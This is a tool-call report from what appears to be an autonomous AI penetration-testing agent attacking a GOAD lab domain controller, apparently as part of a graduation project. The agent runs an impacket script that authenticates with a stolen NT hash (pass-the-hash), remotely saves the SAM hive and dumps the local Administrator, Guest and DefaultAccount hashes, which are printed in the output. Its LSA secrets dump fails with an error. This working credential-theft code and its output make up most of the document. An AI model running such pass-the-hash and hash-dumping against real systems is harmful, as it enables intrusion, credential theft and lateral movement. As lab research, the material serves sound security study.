# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3N8FINbz5ZbKnEJ2YCTsAyeT1Hf
- **Identifier**: dc11_sam_dump_fixed

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: 0,1
accepted_exit_codes: ""
command: |-
    cd /tmp && timeout 240 python3 - <<'PY'
    import traceback
    from binascii import unhexlify
    from impacket.smbconnection import SMBConnection
    from impacket.examples.secretsdump import RemoteOperations, SAMHashes, LSASecrets
    IP="192.168.56.11"; NT="831486ac7f26860c9e2f51ac91e1a07a"
    s=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login("robb.stark","","NORTH","",unhexlify(NT))
    ro=RemoteOperations(s, False, IP)
    try:
        ro.enableRegistry()
        bootKey=ro.getBootKey()
        print("[+] bootKey=", bootKey.hex(), flush=True)
        sam=ro.saveSAM()
        print("=== SAM hashes (WINTERFELL DC) ===", flush=True)
        SAMHashes(sam, bootKey, perSecretCallback=lambda a: print(a, flush=True), isRemote=True).dump()
        sec=ro.saveSECURITY()
        print("=== LSA secrets ===", flush=True)
        LSASecrets(sec, bootKey, perSecretCallback=lambda a: print(a, flush=True), remoteOps=ro, isRemote=True).dump()
    except Exception:
        traceback.print_exc()
    finally:
        try: ro.finish()
        except Exception: pass
    PY
runtime_id: abeb31d6-5cda-4f61-a413-41e05068056a
shell: ""
timeout: 300
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0,
    1
  ],
  "duration_ms": 2875,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 300 seconds timeout
[info] Stdout(stream):
[+] bootKey= 82ee58af282f7f45a0884477f1b4c952
=== SAM hashes (WINTERFELL DC) ===

[info] Stdout(stream):
Administrator:500:aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
=== LSA secrets ===

[info] Stderr(stream):
/home/djx/.local/lib/python3.8/site-packages/OpenSSL/SSL.py:16: CryptographyDeprecationWarning: Python 3.8 is no longer supported by the Python core team and support for it is deprecated in cryptography. The next release of cryptography will remove support for Python 3.8.
  from cryptography import x509
Traceback (most recent call last):
  File "<stdin>", line 17, in <module>
AttributeError: 'LSASecrets' object has no attribute 'dump'

[info] Process observation complete in 2875ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/25_bash_dc11_sam_dump_fixed/manifest.json)
